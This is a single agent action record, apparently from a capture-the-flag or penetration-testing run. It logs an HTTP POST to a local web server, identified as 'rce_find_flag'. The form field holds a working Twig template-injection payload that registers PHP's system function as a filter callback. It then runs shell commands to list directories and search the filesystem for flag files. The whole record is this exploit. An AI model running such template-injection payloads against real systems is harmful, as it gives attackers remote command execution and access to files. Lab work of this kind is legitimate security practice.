# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"{{params(p)}}"},"fuzztag":true,"max-requests":1,"method":"POST","timeout":15,"url":"http://127.0.0.1:8080/","variables":{"p":"{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('ls -la / ; echo ---; ls -la /var/www/html; echo ---; find / -maxdepth 4 -iname \"*flag*\" 2\u003e/dev/null')}}"}},"identifier":"rce_find_flag"}
```

